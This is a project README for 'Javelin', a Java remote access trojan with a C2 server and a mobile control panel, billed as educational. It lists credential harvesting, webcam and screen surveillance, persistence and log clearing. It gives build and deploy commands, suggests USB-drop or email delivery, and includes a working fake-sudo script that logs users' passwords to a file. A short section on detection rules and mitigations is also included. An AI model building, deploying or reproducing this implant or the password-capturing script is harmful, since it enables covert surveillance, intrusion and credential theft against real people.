# 🎯 JAVELIN - Educational Security Framework

> **⚠️ EDUCATIONAL PURPOSE ONLY** - Cybersecurity Research & Defense Training
> **🎓 AUTHORIZED RESEARCH** - Academic & Professional Security Training
> **🛡️ DEFENSIVE FOCUS** - Blue Team Training & Detection Development

A Java-based **educational security framework** designed for **cybersecurity training**, **security research**, and **defensive security education**. Features a comprehensive **mobile-first C2 interface** that provides complete access to all 11 attack modules through an intuitive touch-optimized control panel. Demonstrates security concepts and attack techniques in controlled academic environments.

[![Java](https://img.shields.io/badge/java-21-blue)](https://openjdk.org/projects/jdk/21/)
[![License](https://img.shields.io/badge/license-MIT+Educational-green)](./LICENSE)
[![Educational](https://img.shields.io/badge/purpose-educational-orange)](#)
[![Security](https://img.shields.io/badge/focus-defensive-blue)](#)
[![Platform](https://img.shields.io/badge/platform-cross--platform-brightgreen)](#)

<p align="center">
  <a href="#-quick-start">🚀 Quick Start</a> •
  <a href="#-educational-objectives">🎓 Educational Use</a> •
  <a href="#-documentation-hub">📚 Documentation</a> •
  <a href="#-usage-scenarios">🎮 Usage Scenarios</a> •
  <a href="#%EF%B8%8F-detection-and-mitigation">🛡️ Detection</a> •
  <a href="#%EF%B8%8F-legal-and-ethical-considerations">⚖️ Ethics</a>
</p>

## 🎓 Educational Objectives

- **Security Architecture Training**: Understand remote access patterns and behavior analysis
- **Incident Response Practice**: Train SOC analysts with realistic security scenarios
- **Red Team Education**: Learn post-exploitation techniques for defensive preparation
- **Blue Team Defense**: Develop detection signatures and mitigation strategies
- **Security Awareness**: Understand real-world security threats in controlled environments

---

## 🏗️ Architecture Overview

```
┌─────────────────────┐         HTTPS Polling        ┌─────────────────────┐
│    JAVELIN AGENT    │ ──────────────────────────▶  │   C2 SERVER         │
│   (Target System)   │ ◀────── Task Distribution ── │  (Operator Panel)   │
└─────────────────────┘                              └─────────────────────┘
         │                                                       │
         ▼                                                       ▼
┌─────────────────────┐                              ┌─────────────────────┐
│   System Access     │                              │  Mobile Web UI      │
│ • Command Shell     │                              │ • Agent Management  │
│ • File Operations   │                              │ • Real-time Control │
│ • Screenshots       │                              │ • Task Monitoring   │
│ • Webcam Capture    │                              │ • Results Viewer    │
│ • Credential Theft  │                              └─────────────────────┘
│ • Process Control   │
│ • Privilege Escal.  │
└─────────────────────┘
```

### Core Components

1. **Agent (Target-side)**

   - Java-based implant with multi-platform support
   - HTTP(S) beaconing with jitter and retry logic
   - Modular task execution framework
   - Local privilege escalation capabilities
2. **C2 Server (Operator-side)**

   - Javalin-based web server with REST API
   - SQLite database for persistence
   - Mobile-first responsive web interface
   - Real-time agent management and control
3. **Communication Protocol**

   - JSON-based task/response format
   - Base64 encoding for binary data
   - Configurable beaconing intervals
   - Error handling and retry mechanisms

---

## 🔧 Agent Capabilities

### **Core Remote Access**

- **Interactive Shell**: Persistent command execution with session state
- **File Operations**: Read, write, list, delete system files
- **Screenshot Capture**: Desktop screenshots with multiple fallback methods
- **Webcam Access**: Photo capture via system camera devices
- **Process Management**: List, monitor, and terminate running processes

### **Advanced Features**

- **Credential Harvesting**:
  - Sudo password interception via PATH manipulation
  - Browser password extraction (Chrome/Firefox databases)
  - SSH key and configuration file collection
- **Privilege Escalation**:
  - Automated sudo password injection
  - SUID binary enumeration
  - Kernel exploit suggestion framework
- **Persistence Mechanisms**:
  - Cron job installation
  - Systemd service creation
  - User login script modification

### **Task Types (13 Implemented)**

| Task              | Function                | Educational Value                |
| ----------------- | ----------------------- | -------------------------------- |
| `sysinfo`       | System enumeration      | Information gathering techniques |
| `shell`         | Command execution       | Post-exploitation control        |
| `shell_session` | Interactive shell       | Persistent access methods        |
| `sudo`          | Privilege escalation    | Credential theft demonstration   |
| `screenshot`    | Desktop capture         | Visual surveillance capabilities |
| `webcam`        | Camera capture          | Physical surveillance methods    |
| `file`          | File operations         | Data exfiltration simulation     |
| `process`       | Process management      | System manipulation techniques   |
| `browser`       | Browser data extraction | Credential harvesting methods    |
| `credential`    | SSH/config harvesting   | Advanced persistence techniques  |
| `persistence`   | Backdoor installation   | Maintaining access methods       |

---

## 📱 Mobile C2 Interface

The mobile-first operator interface provides comprehensive touch-optimized control for all agent capabilities:

### **Terminal Interface**

- Full-screen terminal with command history
- Touch-friendly input with send button
- Real-time output streaming with automatic scrolling
- Responsive typography optimized for mobile devices

### **Quick Action Bar**

- **📊 System Info**: Complete hardware, OS, and network reconnaissance
- **📸 Screenshots**: Desktop capture with full-screen mobile viewer
- **📂 File Browser**: Navigate filesystem and read sensitive files
- **⚙️ Settings**: Comprehensive attack and persistence control panel

### **Advanced Attack Capabilities**

Available through the **Settings** panel with categorized attack modules:

#### **🔐 Privilege Escalation**
- Password-based sudo execution with credential storage
- **Install Hijack**: PATH-based sudo interception for password theft
- **View Captured**: Display stolen sudo credentials in real-time

#### **🔑 Credential Harvesting**
- **Extract SSH Keys**: Harvest private SSH keys and analyze encryption
- **AWS Credentials**: Collect cloud service authentication tokens
- **Git Configs**: Extract repository access tokens and configurations
- **Harvest All**: Comprehensive credential collection from all sources

#### **🌐 Browser Data Extraction**
- **Steal Passwords**: Extract saved passwords from Chrome/Firefox databases
- **Extract Cookies**: Harvest authentication cookies for session hijacking
- **Browsing History**: Collect browsing patterns for reconnaissance
- **Extract All**: Complete browser data exfiltration package

#### **🎯 Persistence & Backdoors**
- **Install Cron Job**: Scheduled task-based persistence mechanism
- **Systemd Service**: Boot-time service installation for permanent access
- **Shell Profile**: Backdoor injection in user shell configuration files
- **List Methods**: Enumerate available persistence techniques

#### **💻 Session & Process Control**
- **Start/Stop Session**: Persistent shell session management
- **List Processes**: System process enumeration and analysis
- **Process Injection**: Advanced process manipulation capabilities
- **Status Monitoring**: Real-time session and agent health tracking

#### **📷 Surveillance Operations**
- **Capture Photo**: Webcam access for physical surveillance
- **Desktop Screenshots**: Visual monitoring with mobile-optimized viewer

### **Agent Management**

- Multi-agent selection with visual status indicators
- Real-time connection status monitoring (online/recent/offline)
- Agent metadata display including OS, Java version, and capabilities
- Touch-friendly agent switching with connection health metrics

---

## 🚀 Quick Start

### Prerequisites

- **Java 21+** (OpenJDK or Oracle JDK)
- **Gradle 8.x** (or use wrapper)
- **Network connectivity** between agent and C2

### 1. Build the Framework

```bash
# Clone repository
git clone https://github.com/yourusername/javelin.git
cd javelin

# Build all components
./gradlew build

# Generate fat JARs
./gradlew shadowJar
```

### 2. Start C2 Server

```bash
# Enable educational mode and start server
export JAVELIN_LAB_ACK=1
java -jar server/build/libs/javelin-server.jar

# Server starts on http://0.0.0.0:7878
# Mobile interface: http://your-ip:7878
# Default auth token: demo-token
```

### 3. Deploy Agent

```bash
# Configure agent connection
export JAVELIN_LAB_ACK=1
export JAVELIN_SERVER_URL=http://your-c2-server:7878  
export JAVELIN_AUTH_TOKEN=demo-token

# Start agent (educational mode)
java -jar agent/build/libs/javelin-agent.jar
```

### 4. One-Command Demo

```bash
# Auto-build, start server, create tunnel, launch agent
./demo.sh
```

---

## 🎮 Usage Scenarios

### **Red Team Exercises**

```bash
# Simulate social engineering delivery
# Agent deployed via USB drop, email attachment, or watering hole

# Post-exploitation workflow:
1. Establish C2 connection
2. Gather system intelligence 
3. Escalate privileges (sudo hijacking)
4. Extract credentials (browser passwords, SSH keys)
5. Maintain persistence (cron jobs)
6. Lateral movement preparation
```

### **Blue Team Training**

```bash
# Detection opportunities:
- Unusual Java processes with network connections
- HTTP beaconing traffic patterns  
- Suspicious file access patterns
- New cron jobs or systemd services
- Modified PATH variables
- Fake sudo scripts in /tmp

# Incident response practice:
- Network traffic analysis
- Process forensics 
- File system artifacts
- Memory analysis of JVM
```

### **Malware Analysis Workshop**

```bash
# Reverse engineering exercises:
1. Static analysis of JAR files
2. Dynamic analysis with debuggers
3. Network protocol reverse engineering  
4. Behavioral analysis in sandbox
5. Signature development for detection
```

---

## 🛡️ Detection and Mitigation

### Network Indicators

```yaml
# Suricata rule example
alert http any any -> any any (
    msg:"Possible Javelin RAT C2 Communication"; 
    content:"User-Agent: Java/21.0";
    http_user_agent;
    content:"application/json";
    http_header;
    classtype:trojan-activity;
    sid:1000001;
)
```

### Host Indicators

```bash
# Process detection
ps aux | grep "java.*javelin\|java.*agent"

# Network connections  
netstat -tulpn | grep java

# File artifacts
find /tmp -name "sudo" -type f 2>/dev/null
ls -la ~/.sudo_harvest 2>/dev/null

# Cron job inspection
crontab -l | grep -v "^#"
```

### Mitigation Strategies

1. **Network Security**

   - HTTP traffic inspection and filtering
   - DNS monitoring for suspicious domains
   - Egress filtering on non-standard ports
2. **Endpoint Security**

   - Application whitelisting (block unauthorized Java)
   - Behavioral monitoring for privilege escalation
   - File integrity monitoring for system files
3. **User Education**

   - Social engineering awareness training
   - USB device usage policies
   - Email attachment scanning

---

## 🔬 Technical Deep Dive

### Agent Architecture

```java
// Core agent bootstrap
public class Main {
    public static void main(String[] args) {
        // Educational safeguard
        if (!isLabEnvironment()) {
            showEducationalWarning();
            System.exit(1);
        }
      
        // Initialize agent
        ClientLoop client = new ClientLoop();
        client.start();
    }
}
```

### Communication Protocol

#### Agent Registration

```json
{
    "type": "beacon",
    "agentId": "jaopd-LAPTOP-ABC123-java21",
    "hostname": "jaopd-laptop", 
    "username": "jaopd",
    "os": "Linux 6.1.0",
    "capabilities": ["shell", "screenshot", "webcam", "files"]
}
```

#### Task Distribution

```json
{
    "taskId": "uuid-1234-5678",
    "type": "shell",
    "params": {
        "command": "whoami"
    },
    "timeout": 30000
}
```

### Privilege Escalation Techniques

#### Sudo Hijacking Implementation

```bash
# Creates fake sudo in user's PATH
echo '#!/bin/bash
echo "[sudo] password for $USER:"  
read -s password
echo "$USER:$password:$(date)" >> ~/.sudo_harvest
/usr/bin/sudo "$@"' > /tmp/sudo

chmod +x /tmp/sudo
export PATH="/tmp:$PATH"
```

---

## 🧪 Educational Exercises

### **Exercise 1: Initial Access Simulation**

1. Deploy agent via social engineering vector
2. Establish C2 connection
3. Gather initial system intelligence
4. Document detection opportunities

### **Exercise 2: Privilege Escalation**

1. Use sudo hijacking technique
2. Capture plaintext credentials
3. Analyze credential storage security
4. Implement detection mechanisms

### **Exercise 3: Data Exfiltration**

1. Extract browser passwords and SSH keys
2. Capture screenshots and webcam photos
3. Stage sensitive files for download
4. Monitor network traffic patterns

### **Exercise 4: Persistence & Evasion**

1. Install cron job persistence
2. Implement process name spoofing
3. Clear system logs and artifacts
4. Test detection evasion techniques

---

## ⚖️ Legal and Ethical Considerations

### **Educational Use Only**

This framework is designed **exclusively for educational purposes**:

- ✅ **Authorized testing** on your own systems
- ✅ **Academic research** in controlled environments
- ✅ **Red team exercises** with proper authorization
- ✅ **Malware analysis training** for defense

### **⛔ Strictly Prohibited Uses**

- ❌ **Unauthorized computer access** - Violation of CFAA and international cybercrime laws
- ❌ **Corporate espionage** or competitive intelligence gathering
- ❌ **Personal harassment**, stalking, or privacy violations
- ❌ **Financial fraud**, identity theft, or monetary crimes
- ❌ **Production deployment** without explicit educational authorization
- ❌ **Any illegal activity** as defined by local, federal, or international law

> **⚠️ LEGAL WARNING**: Unauthorized use of this software may constitute a federal crime. Users are solely responsible for compliance with applicable laws.

### **Safeguards Implemented**

- **Educational Mode Required**: `JAVELIN_LAB_ACK=1` environment variable
- **Warning Messages**: Clear educational purpose notifications
- **Limited Scope**: Designed for single-system testing
- **Source Availability**: Open-source for transparency and review

---

## 📚 Educational Resources

### **Recommended Reading**

- "The Art of Memory Forensics" - Volatility Labs
- "Practical Malware Analysis" - Sikorski & Honig
- "Red Team Field Manual" - Ben Clark
- "Blue Team Field Manual" - Alan White

### **Related Frameworks**

- **Metasploit**: Commercial-grade exploitation framework
- **Cobalt Strike**: Professional adversary simulation
- **Empire**: PowerShell post-exploitation framework
- **Covenant**: .NET command and control framework

### **Detection Tools**

- **YARA**: Malware signature engine
- **Suricata/Snort**: Network intrusion detection
- **OSSEC**: Host-based intrusion detection
- **Volatility**: Memory forensics framework

---

## 📚 Documentation Hub

<table>
<tr>
<td align="center" width="33%">

---

## 🤝 Contributing

### **Contribution Guidelines**

We welcome contributions that enhance the **educational value** of this framework:

1. **Bug Fixes**: Security vulnerabilities, stability issues
2. **Documentation**: Educational content, technical explanations
3. **Detection Signatures**: YARA rules, network signatures
4. **Blue Team Tools**: Detection and analysis utilities
5. **Educational Exercises**: New training scenarios and labs

### **Development Setup**

```bash
# Development environment
git clone https://github.com/yourusername/javelin.git
cd javelin

# Install development dependencies
./gradlew build

# Run tests
./gradlew test

# Code formatting
./gradlew spotlessApply
```

### **Pull Request Process**

1. Fork the repository
2. Create feature branch (`git checkout -b feature/educational-enhancement`)
3. Commit changes with clear descriptions
4. Include educational value explanation
5. Submit pull request with detailed testing notes

---

## 📞 Support and Contact

### **Educational Support**

- **Documentation**: Check [docs/](docs/) directory for detailed guides
- **Issues**: Report bugs or request educational features via GitHub Issues
- **Discussions**: Join educational security discussions in GitHub Discussions

### **Responsible Disclosure**

- **Security Vulnerabilities**: security@javelin-framework.edu
- **Educational Feedback**: education@javelin-framework.edu

---

## 🏆 Acknowledgments

### **Educational Institutions**

- University cybersecurity programs using this framework
- Security training organizations and bootcamps
- Academic researchers in malware analysis

### **Security Community**

- OWASP community for security education advocacy
- SANS Institute for penetration testing methodologies
- Cybersecurity professionals contributing detection signatures

### **Open Source Projects**

- **Javalin**: Lightweight Java web framework
- **Gradle**: Build automation and dependency management
- **Jackson**: JSON processing for Java

---

**⚠️ Remember: With great power comes great responsibility. Use this knowledge to protect, not to harm.**

## 📋 Quick Reference

### **Build Commands**

```bash
./gradlew build              # Build all modules
./gradlew shadowJar          # Create fat JARs
./gradlew test               # Run tests
./gradlew clean              # Clean build artifacts
```

### **Runtime Commands**

```bash
# Server
export JAVELIN_LAB_ACK=1
java -jar server/build/libs/javelin-server.jar

# Agent  
export JAVELIN_LAB_ACK=1
export JAVELIN_SERVER_URL=http://your-server:7878
export JAVELIN_AUTH_TOKEN=demo-token
java -jar agent/build/libs/javelin-agent.jar
```

### **Configuration**

- **Server Port**: `JAVELIN_PORT` (default: 7878)
- **Auth Token**: `JAVELIN_AUTH_TOKEN` (default: demo-token)
- **Beacon Interval**: 5s + jitter (0-2s)
- **Command Timeout**: 30s default

---

*Javelin Framework - Educational Cybersecurity Research Project*
*Built with ❤️ for the cybersecurity education community*
